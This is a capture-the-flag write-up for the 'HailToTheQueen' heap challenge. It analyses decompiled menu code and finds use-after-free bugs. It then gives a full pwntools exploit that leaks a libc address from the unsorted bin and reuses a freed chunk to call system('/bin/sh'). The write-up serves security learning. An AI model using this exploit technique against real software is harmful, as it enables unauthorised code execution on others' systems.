# HailToTheQueen

Another binary exploitation challenge

```sh
(virenv) andrei2308@andrei2308:~/ctf-ism/work/92_queen$ file HailToTheQueen
HailToTheQueen: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter ./ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=898d710852f6a0492741326464fb1a715a717111, stripped
(virenv) andrei2308@andrei2308:~/ctf-ism/work/92_queen$ ./HailToTheQueen
== PetPals v2 ==

1) adopt  2) release  3) note  4) show  5) new-diary  6) burn-diary  7) read-diary  8) exit
> 8
```

A classical heap exploitation menu. Let's check the protections

```sh
(virenv) andrei2308@andrei2308:~/ctf-ism/work/92_queen$ checksec --file HailToTheQueen
[*] '/home/andrei2308/ctf-ism/work/92_queen/HailToTheQueen'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3ff000)
    RUNPATH:    b'.'
    SHSTK:      Enabled
    IBT:        Enabled
```

Breakdown:

- Partial RELRO so we can overwrite GOT entries
- No PIE so all addresses are fixed
- No canary so we can directly smash the stack

Let's see the decompiled code and breakdown the menu and the primitives.

Option 1:

```C
if ( option != 1 )
                  break;
                printf("slot: ");
                read_slot = read_option();
                if ( (unsigned int)read_slot < 8 )
                {
                  *((_QWORD *)&heap_pointers_list + read_slot) = malloc(0x20u);
                  **((_QWORD **)&heap_pointers_list + read_slot) = intrin_message;// first 8 bytes ptr to func
                  printf("name: ");
                  read(0, (void *)(*((_QWORD *)&heap_pointers_list + read_slot) + 8LL), 0x17u);// next + 8 in chunk, our input
                  puts("adopted!");
                }
              }
```

It allocates a 0x20 size chunk at an entry and in it:

- first 8 bytes are a pointer to **intrin_message** function
- next bytes are our input

Option 2

```C
if ( option != 2 )
                break;
              printf("slot: ");
              free_slot = read_option();
              if ( (unsigned int)free_slot < 8 && *((_QWORD *)&heap_pointers_list + free_slot) )
              {
                free(*((void **)&heap_pointers_list + free_slot));// free without nulling the pointer -> dangling pointer uaf
                puts("released.");
              }
```

It frees an entry, but it misses a crucial thing, it doesn't NULL the pointer, meaning we have a pointer in a freed chunk (Use After Free)

Option 3

```C
if ( option != 3 )
              break;
            alloc_raw_note = malloc(0x20u);
            printf("note (0x20 raw): ");
            read(0, alloc_raw_note, 0x20u);     // system addr + binsh addr will go here
            puts("noted.");
```

It allocates a raw note where we can write all the 0x20 bytes

Option 4

```C
if ( option != 4 )
            break;
          printf("slot: ");
          v7 = read_option();
          if ( (unsigned int)v7 < 8 && *((_QWORD *)&heap_pointers_list + v7) )
            (**((void (__fastcall ***)(__int64))&heap_pointers_list + v7))(*((_QWORD *)&heap_pointers_list + v7) + 8LL);// deref first 8 bytes and call the func with chunk + 8 bytes
```

Due to the decompilation format, this was a little bit harder to figure out, but after reading some IDA docs of __fastcall I managed to find out that it just takes the first 8 bytes of the chunk, and jumps to them with the next bytes as an argument.

Option 5

```C
if ( option != 5 )
          break;
        buf = malloc(0x500u);
        malloc(0x20u);
        printf("entry: ");
        read(0, buf, 0x100u);
        puts("saved.");
```

Allocates a big chunk (0x500) and let's us write in it. Another 0x20 is allocated, maybe for avoiding the merging with the top chunk.

Option 6

```C
if ( option != 6 )
        break;
      if ( buf )
        free(buf);
      puts("burned.");
```

Frees the big buffer, but again it doesn't NULL the pointer.

Option 7

```C
if ( option != 7 )
      break;
    if ( buf )
    {
      printf("recollection: ");
      write(1, buf, 8u);
      putchar(10);
    }
```

It prints the first 8 bytes of the buffer. From here we will leak since it is the only option that prints something.

The binary doesn't have any **system** or **/bin/sh** strings linked so we need to take those from the libc. I don't have the remote again to find the libc, but the approach was straightforward:

- leak a value
- calculate its offset
- search for the symbol in `libc.rip` 
- find the libc version and link it (I usually link by using pwninit)

I am using glibc 2.39 since this was the one used also by the challenge.

With the primitives explained we map out the exploit.
Two steps:

- leak and calculate system address in libc
- have a chunk with system as first 8 bytes and /bin/sh after and use option 4 to call that

For the first step:

- We allocate a big note
- We free it (but the *buffer still points to it)
- We write it and we have a libc address

From gdb

```sh
pwndbg> bins
tcachebins
empty
fastbins
empty
unsortedbin
all: 0x405290 —▸ 0x7ffff7e03b20 ◂— 0x405290
smallbins
empty
largebins
empty
pwndbg>
```

Our chunk is in unsorted bin, but buffer still points to it so when we choose option 7, it will leak `0x7ffff7e03b20`. This addresses changes everytime, but its offset doesn't.

```sh
pwndbg> vmmap libc
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
               Start                End Perm     Size  Offset File (set vmmap-prefer-relpaths on)
            0x405000           0x426000 rw-p    21000       0 [heap]
►     0x7ffff7c00000     0x7ffff7c28000 r--p    28000       0 libc.so.6
►     0x7ffff7c28000     0x7ffff7db0000 r-xp   188000   28000 libc.so.6
►     0x7ffff7db0000     0x7ffff7dff000 r--p    4f000  1b0000 libc.so.6
►     0x7ffff7dff000     0x7ffff7e03000 r--p     4000  1fe000 libc.so.6
►     0x7ffff7e03000     0x7ffff7e05000 rw-p     2000  202000 libc.so.6
      0x7ffff7e05000     0x7ffff7e12000 rw-p     d000       0 [anon_7ffff7e05]
```

We get the libc base addr `0x7ffff7c00000` and calculate the offset of the leak as `0x7ffff7e03b20` - `0x7ffff7c00000` and get `0x203b20`

Then we can simply calculate the system offset. The first part of the exploit

```python
from pwn import *

r = process('./HailToTheQueen')
context.arch = 'amd64'
context.log_level = 'debug'
elf = ELF('./HailToTheQueen')
libc = ELF('./libc.so.6')

def send_option(option):
    r.sendlineafter(b'\n> ',option)

def add_chunk(slot, name):
    send_option(b'1')
    r.sendlineafter(b'slot: ',slot)
    r.sendlineafter(b'name: ',name)

def release_chunk(slot):
    send_option(b'2')
    r.sendlineafter(b'slot: ',slot)

def add_raw_note(note):
    send_option(b'3')
    r.sendlineafter(b'raw): ',note)

def call(slot):
    send_option(b'4')
    r.sendlineafter(b'slot: ',slot)

def add_entry(entry):
    send_option(b'5')
    r.sendlineafter(b'entry: ',entry)

def free_entry():
    send_option(b'6')

def recollect():
    send_option(b'7')
    r.recvuntil(b'recollection: ')
    return u64(r.recvn(8))

add_entry(b'test')
free_entry()
leak = recollect()
log.info(f"leak = {leak:#x}")

# from the debugger 0x7ffff7e03b20 (leak value, main_arena + 8) - 0x7ffff7c00000 (libc_base) = 203B20 (offset -> always stays the same)
offset = 0x203b20

libc.address = leak - offset
system = libc.sym["system"]
binsh = next(libc.search("/bin/sh")) # i realized after that we don't need the addr, but the raw value to be passed

log.info(f"system_addr: {system:#x}")
log.info(f"binsh_addr: {binsh:#x}")
log.info(f"libc_base: {libc.address:#x}")
```

After that, the exploit is straightforward:

- Allocate a 0x20 note
- Free it (we still have a pointer to it)
- Allocate a raw note (it will return the same 0x20 chunk freed earlier, therefore we have achieved heap deception). There we write address of system and the the string /bin/sh null terminated
- Call option 4 on that entry and it spawns a shell

Full exploit

```python
from pwn import *

r = process('./HailToTheQueen')
context.arch = 'amd64'
context.log_level = 'debug'
elf = ELF('./HailToTheQueen')
libc = ELF('./libc.so.6')

def send_option(option):
    r.sendlineafter(b'\n> ',option)

def add_chunk(slot, name):
    send_option(b'1')
    r.sendlineafter(b'slot: ',slot)
    r.sendlineafter(b'name: ',name)

def release_chunk(slot):
    send_option(b'2')
    r.sendlineafter(b'slot: ',slot)

def add_raw_note(note):
    send_option(b'3')
    r.sendlineafter(b'raw): ',note)

def call(slot):
    send_option(b'4')
    r.sendlineafter(b'slot: ',slot)

def add_entry(entry):
    send_option(b'5')
    r.sendlineafter(b'entry: ',entry)

def free_entry():
    send_option(b'6')

def recollect():
    send_option(b'7')
    r.recvuntil(b'recollection: ')
    return u64(r.recvn(8))

add_entry(b'test')
free_entry()
leak = recollect()
log.info(f"leak = {leak:#x}")

# from the debugger 0x7ffff7e03b20 (leak value, main_arena + 8) - 0x7ffff7c00000 (libc_base) = 203B20 (offset -> always stays the same)
offset = 0x203b20

libc.address = leak - offset
system = libc.sym["system"]
binsh = next(libc.search("/bin/sh")) # i realized after that we don't need the addr, but the raw value to be passed

log.info(f"system_addr: {system:#x}")
log.info(f"binsh_addr: {binsh:#x}")
log.info(f"libc_base: {libc.address:#x}")

# now that we have everything we need
# target: use call where we have: first 8 bytes address of system and then /bin/sh str
# 1 -> write /bin/sh. chunk format: func_ptr + /bin/sh
# 2 -> free the slot -> goes in the bin (tcache or fastbin). no nullptr so we have a pointer in a freed chunk
# 3 -> alloc -> gets the same freed chunk back -> write the address of system (+ /bin/sh? to see in debugger. it is easierrr)
# call -> deref ptr to system and call system with chunk + 8 so /bin/sh

add_chunk(b'0',b'youshallbepwned') # 0x20 chunk
release_chunk(b'0') # freed, but we still have a pointer there
payload = p64(system) + b'/bin/sh\x00'
add_raw_note(payload)
call(b'0')
r.interactive()
```
